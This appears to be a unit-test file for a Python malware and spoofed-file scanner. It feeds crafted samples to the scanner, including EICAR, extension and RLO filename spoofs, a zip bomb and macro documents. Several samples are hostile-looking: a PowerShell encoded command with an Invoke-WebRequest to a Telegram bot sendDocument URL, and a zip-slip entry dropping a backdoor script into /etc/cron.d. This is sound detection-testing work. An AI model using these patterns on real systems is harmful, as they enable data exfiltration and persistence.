"""Unit tests for Bonteay pure-stdlib Python malware & spoofed-file scanner."""

from __future__ import annotations

import io
import os
import sys
import unittest
import zipfile

# Allow running directly via `python3 -m unittest discover -s tests -v`
SCANNER_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if SCANNER_ROOT not in sys.path:
    sys.path.insert(0, SCANNER_ROOT)

from core.content_heuristics import EICAR_SIGNATURE
from core.scanner import scan_bytes


def _make_zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, mode="w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, content in members.items():
            zf.writestr(name, content)
    return buf.getvalue()


class BonteayScannerTests(unittest.TestCase):
    def test_clean_text_file_is_safe(self) -> None:
        report = scan_bytes(b"Hello team, meeting notes for Monday.", "meeting-notes.txt")
        self.assertEqual(report.verdict, "SAFE")
        self.assertEqual(report.riskScore, 0)
        self.assertEqual(report.findings, [])

    def test_clean_png_image_is_safe(self) -> None:
        png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + b"\x00" * 32
        report = scan_bytes(png, "photo.png")
        self.assertEqual(report.verdict, "SAFE")
        self.assertEqual(report.detectedType, "PNG_IMAGE")

    def test_eicar_signature_is_malicious(self) -> None:
        report = scan_bytes(EICAR_SIGNATURE, "eicar-test.txt")
        self.assertEqual(report.verdict, "MALICIOUS")
        self.assertEqual(report.riskScore, 100)
        self.assertTrue(any(f.code == "EICAR_TEST_SIGNATURE" for f in report.findings))

    def test_disguised_pe_executable_as_pdf(self) -> None:
        fake_pdf = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 128
        report = scan_bytes(fake_pdf, "តារាងប្រាក់ខែ.pdf")
        self.assertEqual(report.verdict, "MALICIOUS")
        self.assertEqual(report.detectedType, "PE_EXECUTABLE")
        self.assertTrue(any(f.code == "MAGIC_EXTENSION_MISMATCH_EXEC" for f in report.findings))

    def test_double_extension_and_lure_keyword(self) -> None:
        report = scan_bytes(b"echo hello", "តារាងប្រាក់ខែ.pdf.exe")
        self.assertEqual(report.verdict, "MALICIOUS")
        codes = {f.code for f in report.findings}
        self.assertIn("DOUBLE_EXTENSION_LURE", codes)
        self.assertIn("DANGEROUS_EXTENSION", codes)
        self.assertIn("TELEGRAM_LURE_KEYWORD", codes)

    def test_space_padding_extension_trick(self) -> None:
        report = scan_bytes(b"echo bad", "salary.xlsx     .bat")
        codes = {f.code for f in report.findings}
        self.assertIn("SPACE_PADDING_EXT_SPOOF", codes)
        self.assertEqual(report.verdict, "MALICIOUS")

    def test_unicode_rlo_spoof_detected(self) -> None:
        # 'invoice' + RLO + 'fdp.exe' renders visually as 'invoiceexe.pdf'
        spoofed = "invoice\u202efdp.exe"
        report = scan_bytes(b"MZ" + b"\x00" * 64, spoofed)
        codes = {f.code for f in report.findings}
        self.assertIn("UNICODE_RLO_SPOOF", codes)
        self.assertEqual(report.verdict, "MALICIOUS")

    def test_powershell_encoded_and_telegram_exfil_script(self) -> None:
        script = (
            b"powershell.exe -EncodedCommand ZQBjAGgAbwAgAGgAaQA=\r\n"
            b"Invoke-WebRequest https://api.telegram.org/bot123:abc/sendDocument\r\n"
        )
        report = scan_bytes(script, "helper.ps1")
        codes = {f.code for f in report.findings}
        self.assertIn("SCRIPT_POWERSHELL_ENCODED", codes)
        self.assertIn("SCRIPT_EXFIL_WEBHOOK", codes)
        self.assertEqual(report.verdict, "MALICIOUS")

    def test_zip_hiding_executable_and_nested_zip(self) -> None:
        zip_bytes = _make_zip(
            {
                "readme.txt": b"Open the report inside.",
                "តារាងប្រាក់ខែ.exe": b"MZ" + b"\x00" * 32,
                "inner.zip": _make_zip({"nested.txt": b"ok"}),
            }
        )
        report = scan_bytes(zip_bytes, "តារាងប្រាក់ខែ.zip")
        codes = {f.code for f in report.findings}
        self.assertIn("ARCHIVE_CONTAINS_EXECUTABLE", codes)
        self.assertIn("ARCHIVE_NESTED", codes)
        self.assertEqual(report.verdict, "MALICIOUS")
        self.assertEqual(len(report.archiveEntries), 3)

    def test_zip_slip_traversal_detected(self) -> None:
        zip_bytes = _make_zip({"../../etc/cron.d/backdoor.sh": b"#!/bin/sh\nwhoami\n"})
        report = scan_bytes(zip_bytes, "backup.zip")
        codes = {f.code for f in report.findings}
        self.assertIn("ARCHIVE_ZIP_SLIP", codes)
        self.assertEqual(report.verdict, "MALICIOUS")

    def test_zip_bomb_ratio_detected(self) -> None:
        # 2 MB of zeroes compresses far above 100:1 ratio
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, mode="w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("zeros.txt", b"\x00" * (2 * 1024 * 1024))
        report = scan_bytes(buf.getvalue(), "huge.zip")
        codes = {f.code for f in report.findings}
        self.assertIn("ARCHIVE_ZIP_BOMB", codes)
        self.assertEqual(report.verdict, "MALICIOUS")

    def test_office_macro_document_detected(self) -> None:
        docm = _make_zip(
            {
                "[Content_Types].xml": b"<Types/>",
                "word/vbaProject.bin": b"macro-bytes",
            }
        )
        report = scan_bytes(docm, "salary.docm")
        codes = {f.code for f in report.findings}
        self.assertIn("OFFICE_MACRO_DETECTED", codes)
        self.assertIn("MACRO_ENABLED_EXTENSION", codes)
        self.assertEqual(report.verdict, "MALICIOUS")

    def test_pdf_with_js_and_openaction(self) -> None:
        pdf = b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /JavaScript (app.alert(1)) >> endobj\n"
        report = scan_bytes(pdf, "invoice.pdf")
        codes = {f.code for f in report.findings}
        self.assertIn("PDF_ACTIVE_EXPLOIT_RISK", codes)
        self.assertEqual(report.verdict, "SUSPICIOUS")

    def test_apk_with_sms_and_accessibility_permissions(self) -> None:
        apk = _make_zip(
            {
                "AndroidManifest.xml": b"BIND_ACCESSIBILITY_SERVICE\x00READ_SMS\x00SEND_SMS",
                "classes.dex": b"dex\n035\x00",
            }
        )
        report = scan_bytes(apk, "banking-update.apk")
        codes = {f.code for f in report.findings}
        self.assertIn("APK_RISKY_PERMISSIONS", codes)
        self.assertEqual(report.verdict, "MALICIOUS")


if __name__ == "__main__":
    unittest.main()
